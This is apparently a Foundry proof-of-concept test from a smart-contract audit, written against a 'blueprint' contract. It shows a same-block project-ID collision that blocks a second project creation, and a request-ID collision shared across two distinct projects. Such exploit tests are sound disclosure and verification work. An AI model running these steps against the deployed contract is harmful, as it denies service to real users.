// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_185_L04_r2 is ExhibitHarness {
    address constant USER = address(0xB0B);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);

        // 1) same-block projectId collision on createProjectID (DoS on second project creation)
        sameBlockProjectIdDoS();

        // 2) same-block proposal requestID collision across two distinct projects
        proposalRequestIdCollision();

        _impact("dos_blocked", 1);
        _impact("broken_invariant", 1);
    }

    function sameBlockProjectIdDoS() private {
        bytes memory data = abi.encodeWithSignature("createProjectID()");

        // legitimate first project creation in this block must succeed
        vm.prank(USER);
        bool okBefore = _probe("secondProjectSameBlock", address(blueprint), data);
        assertTrue(okBefore, "first createProjectID failed");

        // fresh operation of the same kind: a second project creation by the same user in the SAME block
        vm.prank(USER);
        bool okAfter = _probe("secondProjectSameBlock", address(blueprint), data);
        assertFalse(okAfter, "same-block second createProjectID did not revert");

        // control: one block later the identical operation succeeds => block.timestamp salt is the root cause
        vm.warp(block.timestamp + 1);
        vm.prank(USER);
        (bool okNextBlock, ) = address(blueprint).call(data);
        assertTrue(okNextBlock, "createProjectID should succeed in the next block");
    }

    function proposalRequestIdCollision() private {
        string memory param = "eyJ0eXBlIjoiREEiLCJsYXRlbmN5Ijo1fQ";
        string memory url = "https://app.crestal.network";
        bytes32 p1 = keccak256("project-1");
        bytes32 p2 = keccak256("project-2");

        // two distinct projects, same user, same block, same base64RecParam
        vm.startPrank(USER);
        blueprint.createProjectIDAndProposalRequest(p1, param, url);
        blueprint.createProjectIDAndProposalRequest(p2, param, url);
        vm.stopPrank();

        (, bytes32 r1,) = blueprint.getProjectInfo(p1);
        (, bytes32 r2,) = blueprint.getProjectInfo(p2);

        assertTrue(r1 != 0, "proposal requestID missing");
        // distinct projects must never share a request ID; here they do (projectId omitted from hash)
        assertTrue(r1 == r2, "distinct projects do not share proposal requestID; no collision");
    }
}
